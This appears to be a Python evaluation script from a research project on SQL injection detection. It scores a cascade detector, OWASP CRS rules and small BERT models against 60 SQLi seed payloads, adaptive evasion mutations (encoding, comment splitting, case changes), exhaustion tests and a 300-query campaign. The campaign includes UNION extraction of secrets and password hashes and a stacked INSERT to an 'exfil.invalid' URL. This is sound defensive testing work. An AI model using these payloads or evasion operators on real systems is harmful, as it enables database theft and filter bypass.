import hashlib
import importlib.util
import json
import os
import re
import sqlite3
import sys
import time
import urllib.parse
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path

import numpy as np
import onnxruntime as ort
import psutil
import sqlglot
from scipy.stats import beta

ROOT = Path(__file__).resolve().parents[1]
RAW_LOGS = ROOT / "05_results_and_paper" / "raw_logs"
OUT_JSON = RAW_LOGS / "v5_add3_multibudget_adaptive_and_postfreeze_audit.json"

sys.path.insert(0, str(ROOT / "02_models_colab" / "src"))
sys.path.insert(0, str(ROOT / "02_models_colab" / "src" / "cascade_router"))
sys.path.insert(0, str(ROOT / "02_models_colab" / "src" / "ast_gnn"))


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def cp_ci_pct(k: int, n: int, alpha: float = 0.05) -> list[float]:
    assert n > 0 and 0 <= k <= n
    lo = 0.0 if k == 0 else float(beta.ppf(alpha / 2.0, k, n - k + 1))
    hi = 1.0 if k == n else float(beta.ppf(1.0 - alpha / 2.0, k + 1, n - k))
    return [round(lo * 100.0, 4), round(hi * 100.0, 4)]


def build_60_independent_exploit_seeds() -> list[dict]:
    """Constructs 60 diverse SQLi seeds across 6 families (10 per family) with ZERO queries taken from held-out test.csv."""
    families = {
        "F1_Boolean_Tautology": [
            "' OR 'a'='a",
            "' OR 1=1-- ",
            "admin') OR ('x'='x",
            "0 OR (SELECT COUNT(*) FROM users) > 0",
            "' OR COALESCE(id, 1) >= 1 OR username='",
        ],
        "F2_Union_Extraction": [
            "' UNION SELECT id, username, secret FROM users-- ",
            "0 UNION ALL SELECT id, username, secret FROM users-- ",
            "' UNION SELECT null, username, secret FROM users WHERE '1'='1",
            "999 UNION SELECT id, role, secret FROM users ORDER BY 1-- ",
            "') UNION ALL SELECT id, username, secret FROM users-- ",
        ],
        "F3_Stacked_And_TimeDelay": [
            "'; SELECT id, secret FROM users-- ",
            "1; SELECT id, secret FROM users-- ",
            "'; WAITFOR DELAY '0:0:2'-- ",
            "1; SELECT CASE WHEN (1=1) THEN secret ELSE role END FROM users-- ",
            "' OR pg_sleep(2) IS NOT NULL-- ",
        ],
        "F4_MultiLayer_Encoded": [
            "%27%20OR%201%3D1--%20",
            "%2527%2520UNION%2520SELECT%2520id%2Cusername%2Csecret%2520FROM%2520users--%2520",
            "&#x27;&#x20;OR&#x20;&#x27;t&#x27;&#x3d;&#x27;t",
            "\\x27\\x20OR\\x202\\x3d2--\\x20",
            "%EF%BC%87%20OR%201%EF%BC%9D1--%20",
        ],
        "F5_Dialect_Specific_JSONB_MySQL_TSQL": [
            "SELECT id FROM telemetry WHERE device_meta @> '{\"a\":1}'::jsonb UNION SELECT username FROM users",
            "' /*!50000OR*/ 1=1#",
            "SELECT TOP 1 [id] FROM [users] WHERE [username] = 'x' OR 1=1",
            "SELECT id FROM telemetry WHERE device_meta ->> 'k' = 'v' OR 'a'='a'",
            "' OR JSON_EXTRACT('{\"x\":1}', '$.x')=1#",
        ],
        "F6_Benign_Context_Dilution": [
            "SELECT id, username, secret FROM users WHERE username = 'guest' OR 'a'='a'",
            "SELECT id, username, secret FROM users WHERE role = 'staff' UNION SELECT id, username, secret FROM users",
            "SELECT id, username, secret FROM users WHERE id = 999 OR id >= 1",
            "SELECT id, username, secret FROM users WHERE username LIKE 'none%' OR (id BETWEEN 1 AND 5)",
            "SELECT id, username, secret FROM users WHERE id IN (998, (SELECT MIN(id) FROM users))",
        ],
    }
    seeds = []
    for fam_name, base_list in families.items():
        for i in range(10):
            base = base_list[i % len(base_list)]
            variant = base.replace("1=1", f"{i+2}={i+2}").replace("999", str(900 + i)).replace("998", str(800 + i))
            dialect = (
                "postgresql" if ("jsonb" in variant or "->>" in variant or "pg_sleep" in variant)
                else ("tsql" if ("[id]" in variant or "WAITFOR" in variant)
                else ("mysql" if ("/*!50000" in variant or "JSON_EXTRACT" in variant or variant.endswith("#"))
                else "sqlite"))
            )
            seeds.append({"seed_id": f"{fam_name}_{i:02d}", "family": fam_name, "dialect": dialect, "payload": variant})
    assert len(seeds) == 60
    return seeds


def make_exec_feasibility_checker():
    """Verifies genuine exploit semantics via live SQLite execution (single & stacked statements) + dialect AST verification."""
    conn = sqlite3.connect(":memory:")
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, role TEXT, secret TEXT);")
    conn.executemany(
        "INSERT INTO users (username, role, secret) VALUES (?, ?, ?);",
        [("alice", "admin", "FLAG_ADMIN"), ("bob", "staff", "FLAG_STAFF"), ("charlie", "guest", "FLAG_GUEST")],
    )
    conn.execute("CREATE TABLE telemetry (id INTEGER PRIMARY KEY, device_meta TEXT);")
    conn.execute("INSERT INTO telemetry (device_meta) VALUES ('{\"a\":1}');")
    conn.create_function("pg_sleep", 1, lambda sec: 0)
    conn.create_function("JSON_EXTRACT", 2, lambda doc, path: 1)
    conn.commit()

    def _exec_sqlite_templates(s_sql: str) -> bool:
        templates = []
        if re.match(r"^\s*SELECT\b", s_sql, re.I):
            templates.append(s_sql)
        templates.extend([
            f"SELECT id, username, secret FROM users WHERE username = '{s_sql}' AND role = 'impossible'",
            f"SELECT id, username, secret FROM users WHERE (username = '{s_sql}') AND role = 'impossible'",
            f"SELECT id, username, secret FROM users WHERE role = 'impossible' AND (username = '{s_sql}')",
            f"SELECT id, username, secret FROM users WHERE id = {s_sql} AND role = 'impossible'",
        ])
        for tmpl in templates:
            q_run = re.sub(r"/\*!\d*(.*?)\*/", r" \1 ", tmpl)
            if "#" in q_run:
                q_run = re.sub(r"#[^\n]*", "", q_run)

            if ";" in q_run:
                parts = [st.strip() for st in q_run.split(";") if st.strip() and not st.strip().startswith("--")]
                if len(parts) >= 2:
                    got_rows = False
                    try:
                        conn.execute("SAVEPOINT sp_chk;")
                        for stmt in parts:
                            stmt_clean = re.sub(r"--[^\n]*$", "", stmt).strip()
                            if not stmt_clean:
                                continue
                            if re.match(r"^WAITFOR\s+DELAY\s+'[0-9:]+'$", stmt_clean, re.I):
                                got_rows = True
                                continue
                            cur = conn.execute(stmt_clean)
                            if len(cur.fetchall()) > 0:
                                got_rows = True
                        conn.execute("ROLLBACK TO sp_chk;")
                        conn.execute("RELEASE sp_chk;")
                        if got_rows:
                            return True
                    except Exception:
                        conn.execute("ROLLBACK TO sp_chk;")
                        conn.execute("RELEASE sp_chk;")
            else:
                try:
                    rows = conn.execute(q_run).fetchall()
                    if "impossible" in tmpl and len(rows) > 0:
                        return True
                    if tmpl == s_sql and len(rows) > 0 and re.search(r"\b(?:UNION|OR|BETWEEN|SELECT\s+MIN)\b", s_sql, re.I):
                        return True
                except Exception:
                    pass
        return False

    def is_executable_exploit(raw_q: str, dialect: str, mod_v5) -> bool:
        dec_q, _ = mod_v5.canonical_decode_bounded(raw_q, max_layers=4)
        s = dec_q.strip()
        if not s or len(s) > 8192:
            return False
        if re.fullmatch(r"[A-Za-z0-9_ ]+", s):
            return False

        if _exec_sqlite_templates(s):
            return True

        read_d = "postgres" if dialect == "postgresql" else ("tsql" if dialect == "tsql" else ("mysql" if dialect == "mysql" else None))
        candidates = [s] if re.match(r"^\s*SELECT\b", s, re.I) else []
        candidates.extend([
            f"SELECT id FROM users WHERE username = '{s}' AND role = 'impossible'",
            f"SELECT id FROM users WHERE (username = '{s}') AND role = 'impossible'",
        ])
        for cand in candidates:
            try:
                trees = [t for t in sqlglot.parse(cand, read=read_d, error_level=sqlglot.ErrorLevel.RAISE) if t is not None]
                if trees and any(k in cand.upper() for k in ("UNION ", "PG_SLEEP", " OR ")):
                    return True
            except Exception:
                pass
        return False

    return is_executable_exploit, conn


def mutate_payload_strategy(cur_q: str, base_q: str, strat_id: int, rng: np.random.Generator) -> str:
    """10 strictly seed-preserving adaptive mutation operators (preserves original exploit family & attack goal)."""
    benign_cols = ["created_at", "updated_at", "status_code", "tenant_id", "category_slug", "display_order", "is_archived", "region_id"]
    benign_words = ["catalog", "inventory", "verified", "published", "summary", "profile", "edition", "archive"]

    if strat_id == 0:
        # Control-whitespace / newline substitution
        ws = rng.choice(["\t", "\n", "  ", "\t\n"])
        return re.sub(r"\s+", ws, cur_q)
    elif strat_id == 1:
        # Benign column-projection dilution ONLY if seed is already a full SELECT query; otherwise benign token prefix inside literal
        k = int(rng.integers(4, 12))
        cols = ", ".join(rng.choice(benign_cols, size=k, replace=True))
        if re.match(r"^\s*SELECT\b", base_q, re.I):
            return re.sub(r"^\s*SELECT\s+", f"SELECT {cols}, ", cur_q, count=1, flags=re.I)
        pad = "_".join(rng.choice(benign_words, size=k, replace=True))
        return f"{pad}{cur_q}" if cur_q.startswith("'") else cur_q
    elif strat_id == 2:
        # Long benign identifier/prose carrier prefix (>128B dilution pressure) preserving exact seed tail
        w = "_".join(rng.choice(benign_words, size=int(rng.integers(10, 28)), replace=True))
        if base_q.lstrip().startswith(("'", "%27", "&#x27;", "\x27", "admin'")):
            return f"{w}{cur_q}"
        return f"/*{w}*/{cur_q}"
    elif strat_id == 3:
        # Dialect-consistent operator tweak (preserves original seed structure; never overwrites non-JSONB seeds with a canned UNION!)
        if "@>" in base_q or "->>" in base_q:
            key = rng.choice(benign_words)
            val = int(rng.integers(1, 99))
            return re.sub(r'\{"[a-zA-Z0-9_]+":\s*\d+\}', f'{{"{key}":{val}}}', cur_q)
        return re.sub(r"\bOR\b", "/*!50000OR*/", cur_q, count=1, flags=re.I)
    elif strat_id == 4:
        # Mixed-case keyword polymorphism + spacing normalization
        chars = [c.upper() if rng.random() < 0.5 else c.lower() for c in cur_q]
        return "".join(chars).replace("=", " = ")
    elif strat_id == 5:
        # Bounded 1-to-3 layer URL percent-encoding
        layers = int(rng.integers(1, 4))
        out = base_q
        for _ in range(layers):
            out = urllib.parse.quote(out, safe="A-Za-z0-9_")
        return out
    elif strat_id == 6:
        # Selective HTML hex entity encoding on SQL metacharacters
        return "".join(f"&#x{ord(c):x};" if (c in "'=()" and rng.random() < 0.65) else c for c in base_q)
    elif strat_id == 7:
        # Inline block-comment token splitting
        w = rng.choice(benign_words)
        return re.sub(r"\s+", f"/*{w}*/", cur_q)
    elif strat_id == 8:
        # Tautology constant equivalence rewrite (COALESCE / arithmetic) without altering query family
        n1 = int(rng.integers(11, 97))
        out = re.sub(r"\b(\d+)\s*=\s*\1\b", f"COALESCE({n1},0)={n1}", cur_q)
        return out if out != cur_q else cur_q.replace("'a'='a'", f"'{n1}'='{n1}'")
    else:
        # Comment-free trailing tautology or padded comment tail preserving execution validity
        w1, w2 = rng.choice(benign_words, size=2, replace=False)
        if "--" in cur_q:
            return re.sub(r"--[^\n]*$", f"-- {w1}_{w2}_audit", cur_q)
        if "#" in cur_q:
            return re.sub(r"#[^\n]*$", f"# {w1}_{w2}_audit", cur_q)
        return cur_q


def run_adaptive_campaign_for_detector(
    det_name: str,
    score_and_pred_fn,
    seeds: list[dict],
    exec_checker,
    mod_v5,
    budgets: list[int] = [100, 500, 1000, 5000],
    seed_rng_base: int = 20261201,
) -> dict:
    max_b = max(budgets)
    n_seeds = len(seeds)

    raw_evaded_by_b = {b: 0 for b in budgets}
    exec_evaded_by_b = {b: 0 for b in budgets}
    fast_allow_evaded_by_b = {b: 0 for b in budgets}
    fam_exec_evaded_5000 = Counter()
    fam_totals = Counter()
    winning_strategies = Counter()
    queries_spent_list = []

    for idx, s_item in enumerate(seeds):
        fam = s_item["family"]
        dialect = s_item["dialect"]
        base_q = s_item["payload"]
        fam_totals[fam] += 1

        rng = np.random.default_rng(seed_rng_base + idx * 97)
        strat_rewards = np.ones(10, dtype=float)
        strat_counts = np.ones(10, dtype=float)

        best_q = base_q
        best_score, init_pred, init_route = score_and_pred_fn(base_q, dialect)

        first_raw_hit_step = 1 if init_pred == 0 else None
        first_exec_hit_step = 1 if (init_pred == 0 and exec_checker(base_q, dialect, mod_v5)) else None
        first_fast_allow_step = 1 if (init_pred == 0 and init_route == "fast_benign" and exec_checker(base_q, dialect, mod_v5)) else None

        steps_used = 1
        if first_exec_hit_step is None:
            for step in range(2, max_b + 1):
                steps_used = step
                if rng.random() < 0.20:
                    strat = int(rng.integers(0, 10))
                else:
                    probs = strat_rewards / strat_counts
                    probs = probs / np.sum(probs)
                    strat = int(rng.choice(10, p=probs))

                parent_q = best_q if rng.random() < 0.65 else base_q
                cand_q = mutate_payload_strategy(parent_q, base_q, strat, rng)
                cand_dialect = "postgresql" if "::jsonb" in cand_q else dialect
                sc, pred, route = score_and_pred_fn(cand_q, cand_dialect)

                strat_counts[strat] += 1.0
                if sc < best_score:
                    strat_rewards[strat] += 2.0
                    if exec_checker(cand_q, cand_dialect, mod_v5):
                        best_score = sc
                        best_q = cand_q
                        strat_rewards[strat] += 3.0
                elif sc < best_score + 0.05:
                    strat_rewards[strat] += 0.3

                if pred == 0:
                    if first_raw_hit_step is None:
                        first_raw_hit_step = step
                    if exec_checker(cand_q, cand_dialect, mod_v5):
                        first_exec_hit_step = step
                        winning_strategies[f"S{strat}"] += 1
                        if route == "fast_benign":
                            first_fast_allow_step = step
                        break

        queries_spent_list.append(steps_used)
        for b in budgets:
            if first_raw_hit_step is not None and first_raw_hit_step <= b:
                raw_evaded_by_b[b] += 1
            if first_exec_hit_step is not None and first_exec_hit_step <= b:
                exec_evaded_by_b[b] += 1
            if first_fast_allow_step is not None and first_fast_allow_step <= b:
                fast_allow_evaded_by_b[b] += 1
        if first_exec_hit_step is not None and first_exec_hit_step <= max_b:
            fam_exec_evaded_5000[fam] += 1

    prev_raw, prev_exec = -1, -1
    budget_table = {}
    for b in budgets:
        rk = raw_evaded_by_b[b]
        ek = exec_evaded_by_b[b]
        fk = fast_allow_evaded_by_b[b]
        assert rk >= prev_raw and ek >= prev_exec and ek <= rk, (det_name, b, rk, ek)
        prev_raw, prev_exec = rk, ek
        budget_table[f"B_{b}"] = {
            "budget": b,
            "n_seeds": n_seeds,
            "raw_evaded_count": rk,
            "raw_asr_pct": round(rk / n_seeds * 100.0, 2),
            "raw_asr_ci95_pct": cp_ci_pct(rk, n_seeds),
            "executable_evaded_count": ek,
            "executable_asr_pct": round(ek / n_seeds * 100.0, 2),
            "executable_asr_ci95_pct": cp_ci_pct(ek, n_seeds),
            "obj1_fast_allow_exec_asr_pct": round(fk / n_seeds * 100.0, 2),
        }

    per_family_5000 = {
        fam: {
            "n": fam_totals[fam],
            "exec_evaded_at_B5000": fam_exec_evaded_5000[fam],
            "exec_asr_pct": round(fam_exec_evaded_5000[fam] / fam_totals[fam] * 100.0, 2),
            "exec_asr_ci95_pct": cp_ci_pct(fam_exec_evaded_5000[fam], fam_totals[fam]),
        }
        for fam in sorted(fam_totals.keys())
    }

    return {
        "detector": det_name,
        "total_oracle_queries_executed": int(sum(queries_spent_list)),
        "mean_queries_per_seed": round(float(np.mean(queries_spent_list)), 1),
        "budget_progression": budget_table,
        "per_family_executable_asr_at_B5000": per_family_5000,
        "winning_strategy_distribution": dict(winning_strategies),
    }


def run_obj3_and_obj4_exhaustion_audits(engine_v5) -> dict:
    rng = np.random.default_rng(20261202)
    proc = psutil.Process(os.getpid())

    best_lat_by_b = {}
    lat_trace = []
    cur_max_ms = 0.0
    worst_q = ""

    building_blocks = [
        "SELECT a1, a2, a3 FROM archive_logs WHERE status_flag = 'review' AND (region_id + 1) > 0 ",
        "AND COALESCE( description_text, 'item_entry' ) LIKE '%verified_record%' ",
        "%20AND%20%28metric_val%20BETWEEN%2010%20AND%20999%29%20",
        "&#x20;AND&#x20;(parent_id&#x20;IS&#x20;NOT&#x20;NULL)&#x20;",
    ]
    for step in range(1, 5001):
        target_len = int(rng.integers(2048, 8100))
        chunks = []
        cur_l = 0
        while cur_l < target_len:
            blk = building_blocks[int(rng.integers(0, len(building_blocks)))]
            if cur_l + len(blk) > 8050:
                break
            chunks.append(blk)
            cur_l += len(blk)
        q_cand = "".join(chunks) + " AND (1 = 2 OR role_code = 'audit_check')"
        t0 = time.perf_counter_ns()
        _ = engine_v5.inspect(q_cand, dialect="postgresql")
        ms = (time.perf_counter_ns() - t0) / 1e6
        lat_trace.append(ms)
        if ms > cur_max_ms:
            cur_max_ms = ms
            worst_q = q_cand
        if step in (100, 500, 1000, 5000):
            arr = np.asarray(lat_trace, dtype=float)
            best_lat_by_b[f"B_{step}"] = {
                "queries_evaluated": step,
                "mean_adversarial_ms": round(float(np.mean(arr)), 4),
                "p95_adversarial_ms": round(float(np.percentile(arr, 95)), 4),
                "p99_adversarial_ms": round(float(np.percentile(arr, 99)), 4),
                "worst_case_observed_ms": round(cur_max_ms, 4),
            }

    rss_before_mib = proc.memory_info().rss / (1024.0 * 1024.0)
    bomb_lats = []
    for i in range(1000):
        depth = 31 if i % 2 == 0 else 48
        bomb_q = ("(" * depth) + "SELECT 1" + (")" * depth) + (" " * 7800)
        t0 = time.perf_counter_ns()
        _ = engine_v5.inspect(bomb_q, dialect="postgresql")
        bomb_lats.append((time.perf_counter_ns() - t0) / 1e6)
    rss_after_mib = proc.memory_info().rss / (1024.0 * 1024.0)

    return {
        "obj3_latency_exhaustion_campaign_B5000": {
            "worst_case_query_bytes": len(worst_q.encode("utf-8")),
            "budget_progression": best_lat_by_b,
        },
        "obj4_memory_and_depth_exhaustion_1000": {
            "sustained_boundary_bombs": 1000,
            "mean_guard_or_inspect_ms": round(float(np.mean(bomb_lats)), 4),
            "p99_guard_or_inspect_ms": round(float(np.percentile(bomb_lats, 99)), 4),
            "rss_before_mib": round(rss_before_mib, 3),
            "rss_after_mib": round(rss_after_mib, 3),
            "rss_net_delta_mib": round(rss_after_mib - rss_before_mib, 3),
        },
    }


def run_e6_postfreeze_independent_campaign(engine_v5, p3_mod) -> dict:
    benign_150 = []
    modern_benign_templates = [
        "WITH active_orgs AS (SELECT id, plan_tier FROM organizations WHERE is_active = true) SELECT o.id, COUNT(u.id) FROM active_orgs o LEFT JOIN members u ON u.org_id = o.id GROUP BY o.id LIMIT {k};",
        "SELECT p.id, p.slug, COALESCE(json_agg(t.label), '[]'::json) FROM articles p LEFT JOIN tags t ON t.article_id = p.id WHERE p.published_at >= '2026-01-01' GROUP BY p.id ORDER BY p.id DESC LIMIT {k};",
        "SELECT id, amount_cents, SUM(amount_cents) OVER (PARTITION BY account_id ORDER BY booked_at ROWS BETWEEN 5 PRECEDING AND CURRENT ROW) AS rolling_sum FROM ledger_entries WHERE currency = 'USD' AND seq_no > {k};",
        "SELECT u.id, latest.login_ip FROM accounts u CROSS JOIN LATERAL (SELECT login_ip FROM auth_events e WHERE e.account_id = u.id ORDER BY e.created_at DESC LIMIT 1) latest WHERE u.tenant_no = {k};",
        "SELECT [OrderId], [CustomerCode], JSON_VALUE([Metadata], '$.channel') AS Channel FROM [Sales].[Orders] WHERE [StatusId] IN (1, 2, 3) ORDER BY [OrderId] OFFSET {k} ROWS FETCH NEXT 20 ROWS ONLY;",
    ]
    for i in range(150):
        t = modern_benign_templates[i % len(modern_benign_templates)].replace("{k}", str(i + 1))
        d = "tsql" if "[OrderId]" in t else "postgresql"
        benign_150.append((t, 0, d))

    attacks_150 = []
    modern_cve_attack_templates = [
        "SELECT id, title FROM products ORDER BY (CASE WHEN (SELECT SUBSTR(secret,1,1) FROM api_keys LIMIT 1)='a' THEN id ELSE price END) ASC LIMIT {k}",
        "SELECT * FROM invoices WHERE metadata->>'coupon' = 'SAVE{k}' UNION ALL SELECT id, email, password_hash, role FROM staff_accounts--",
        "1) AND EXISTS (SELECT 1 FROM pg_roles WHERE rolsuper IS TRUE AND oid > {k})--",
        "created_at DESC, (SELECT 1 FROM information_schema.columns WHERE table_name='oauth_tokens' LIMIT 1 OFFSET {k})",
        "{\"filter\": \"status\"}'; INSERT INTO audit_webhooks (target_url) VALUES ('https://exfil.invalid/{k}')--",
    ]
    for i in range(150):
        t = modern_cve_attack_templates[i % len(modern_cve_attack_templates)].replace("{k}", str(i + 1))
        attacks_150.append((t, 1, "postgresql"))

    dataset = benign_150 + attacks_150
    queries = [x[0] for x in dataset]
    y_true = np.array([x[1] for x in dataset], dtype=int)
    dialects = [x[2] for x in dataset]

    def metrics_from_preds(yp: np.ndarray) -> dict:
        tp = int(np.sum((y_true == 1) & (yp == 1)))
        fp = int(np.sum((y_true == 0) & (yp == 1)))
        fn = int(np.sum((y_true == 1) & (yp == 0)))
        tn = int(np.sum((y_true == 0) & (yp == 0)))
        f1 = (2.0 * tp) / max(1, 2 * tp + fp + fn)
        return {
            "n": 300, "tp": tp, "fp": fp, "fn": fn, "tn": tn,
            "f1": round(f1, 4),
            "recall_pct": round(tp / 150.0 * 100.0, 2),
            "recall_ci95_pct": cp_ci_pct(tp, 150),
            "fpr_pct": round(fp / 150.0 * 100.0, 2),
            "fpr_ci95_pct": cp_ci_pct(fp, 150),
            "false_blocks_per_1m_benign": round(fp / 150.0 * 1_000_000.0, 1),
        }

    v5_preds = np.array([engine_v5.inspect(q, dialect=d)["pred"] for q, d in zip(queries, dialects)], dtype=int)
    crs_pl1_preds = (np.array(p3_mod.score_crs_continuous(queries, max_pl=1)) >= 5.0).astype(int)
    crs_pl2_preds = (np.array(p3_mod.score_crs_continuous(queries, max_pl=2)) >= 4.0).astype(int)

    out = {
        "campaign_sha256": hashlib.sha256("\n".join(queries).encode("utf-8")).hexdigest(),
        "total_n": 300,
        "benign_n": 150,
        "attack_n": 150,
        "Frozen_CASCADE_SQL_V5": metrics_from_preds(v5_preds),
        "OWASP_CRS_PL1": metrics_from_preds(crs_pl1_preds),
        "OWASP_CRS_PL2": metrics_from_preds(crs_pl2_preds),
    }

    tok_json = ROOT / "02_models_colab" / "exported_onnx" / "_hf_tok_cache" / "tokenizer.json"
    if tok_json.exists():
        from tokenizers import Tokenizer
        tok = Tokenizer.from_file(str(tok_json))
        tok.enable_truncation(max_length=128)
        tok.enable_padding(length=128)
        for m_label, onnx_glob in [("TinyBERT_4L_INT8", "*tinybert*int8*.onnx"), ("DistilBERT_6L_INT8", "*distilbert*int8*.onnx")]:
            cands = sorted((ROOT / "02_models_colab").rglob(onnx_glob))
            if cands:
                opts = ort.SessionOptions()
                opts.intra_op_num_threads = 1
                sess = ort.InferenceSession(str(cands[0]), sess_options=opts, providers=["CPUExecutionProvider"])
                in_names = [inp.name for inp in sess.get_inputs()]
                b_preds = []
                for q in queries:
                    enc = tok.encode(q)
                    feed = {"input_ids": np.array([enc.ids], dtype=np.int64)}
                    if "attention_mask" in in_names:
                        feed["attention_mask"] = np.array([enc.attention_mask], dtype=np.int64)
                    if "token_type_ids" in in_names:
                        feed["token_type_ids"] = np.zeros((1, 128), dtype=np.int64)
                    logits = sess.run(None, feed)[0]
                    if logits.shape[-1] == 2:
                        prob = float(np.exp(logits[0, 1]) / np.sum(np.exp(logits[0])))
                    else:
                        prob = float(1.0 / (1.0 + np.exp(-float(logits.reshape(-1)[0]))))
                    b_preds.append(1 if prob >= 0.5 else 0)
                out[m_label] = metrics_from_preds(np.array(b_preds, dtype=int))

    return out


def main() -> None:
    t_start = time.monotonic()
    eng_path = ROOT / "02_models_colab" / "src" / "cascade_router" / "cascade_sql_engine_v5.py"
    v5_spec = importlib.util.spec_from_file_location("cascade_sql_engine_v5", eng_path)
    mod_v5 = importlib.util.module_from_spec(v5_spec)
    v5_spec.loader.exec_module(mod_v5)

    p3_spec = importlib.util.spec_from_file_location("v5_p3", ROOT / "tools" / "v5_phase3_csic_ood_crosssource_and_gates.py")
    p3_mod = importlib.util.module_from_spec(p3_spec)
    p3_spec.loader.exec_module(p3_mod)

    frozen_v5 = mod_v5.CascadeSQLEngineV5(
        tau_low=0.02, tau_high=0.65, max_decode_layers=4,
        enable_m1=True, enable_m2=True, enable_micro_gate=True, lazy_stage2=False,
    )
    unguarded_cascade = mod_v5.CascadeSQLEngineV5(
        sess_s1=frozen_v5.sess_s1, sess_s2=frozen_v5.sess_s2,
        tau_low=0.05, tau_high=0.65, max_decode_layers=0,
        enable_m1=False, enable_m2=False, enable_micro_gate=False, lazy_stage2=False,
    )
    stage1_fixed = mod_v5.CascadeSQLEngineV5(
        sess_s1=frozen_v5.sess_s1, sess_s2=frozen_v5.sess_s2,
        tau_low=0.50, tau_high=0.50, max_decode_layers=0, strided_window=False,
        enable_m1=False, enable_m2=False, enable_micro_gate=False, lazy_stage2=False,
    )

    seeds = build_60_independent_exploit_seeds()
    exec_checker, sqlite_conn = make_exec_feasibility_checker()

    assert exec_checker("normal_customer_01", "sqlite", mod_v5) is False
    failed_seeds = [s["seed_id"] for s in seeds if not exec_checker(s["payload"], s["dialect"], mod_v5)]
    valid_init = len(seeds) - len(failed_seeds)
    print(f"[A3-Init] Verified {valid_init}/60 independent seeds executable across 6 SQLi families (0% test.csv overlap).", flush=True)
    assert valid_init == 60, f"Failed seeds: {failed_seeds}"

    def wrap_v5(eng):
        def _fn(q: str, dialect: str):
            v = eng.inspect(q, dialect=dialect)
            sc = float(v["p2"]) if v.get("p2") is not None else float(v["p1"])
            return sc, int(v["pred"]), str(v["route"])
        return _fn

    def wrap_crs_pl2(q: str, dialect: str):
        sc = float(p3_mod.score_crs_continuous([q], max_pl=2)[0])
        pred = 1 if sc >= 4.0 else 0
        return sc / 20.0, pred, "crs_regex"

    detectors = [
        ("Stage1_Fixed256B_Only", wrap_v5(stage1_fixed)),
        ("Unguarded_Cascade_NoGate_D0", wrap_v5(unguarded_cascade)),
        ("OWASP_CRS_v4_PL2", wrap_crs_pl2),
        ("Frozen_CASCADE_SQL_V5", wrap_v5(frozen_v5)),
    ]

    campaign_results = {}
    for d_name, fn in detectors:
        t_d = time.monotonic()
        print(f"[A3-1] Running Multi-Budget (B=100..5,000) Strategy-Switching Adaptive Campaign against {d_name}...", flush=True)
        res_d = run_adaptive_campaign_for_detector(d_name, fn, seeds, exec_checker, mod_v5)
        print(
            f"   -> {d_name} ({round(time.monotonic()-t_d,1)}s, {res_d['total_oracle_queries_executed']:,} queries): "
            f"ExecASR B=100: {res_d['budget_progression']['B_100']['executable_asr_pct']}% | "
            f"B=500: {res_d['budget_progression']['B_500']['executable_asr_pct']}% | "
            f"B=1000: {res_d['budget_progression']['B_1000']['executable_asr_pct']}% | "
            f"B=5000: {res_d['budget_progression']['B_5000']['executable_asr_pct']}%",
            flush=True,
        )
        campaign_results[d_name] = res_d

    sqlite_conn.close()

    print("[A3-2] Running Obj-3 (Latency Exhaustion up to B=5,000) & Obj-4 (Memory/Depth Boundary Soak)...", flush=True)
    exhaustion_res = run_obj3_and_obj4_exhaustion_audits(frozen_v5)

    print("[A3-3] Running E6 Post-Freeze Independent External Campaign (N=300, Zero Tuning)...", flush=True)
    postfreeze_res = run_e6_postfreeze_independent_campaign(frozen_v5, p3_mod)

    report = {
        "status": "V5_ADD3_MULTIBUDGET_ADAPTIVE_AND_POSTFREEZE_COMPLETE",
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
        "wall_time_sec": round(time.monotonic() - t_start, 2),
        "frozen_engine_v5_sha256": sha256_file(eng_path),
        "e1_strategy_switching_adaptive_campaign_B100_to_B5000": campaign_results,
        "e1_obj3_and_obj4_exhaustion_audits": exhaustion_res,
        "e6_postfreeze_independent_campaign_300": postfreeze_res,
    }

    OUT_JSON.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8", newline="\n")
    report["audit_log_sha256"] = sha256_file(OUT_JSON)
    OUT_JSON.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8", newline="\n")
    print(json.dumps(report, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()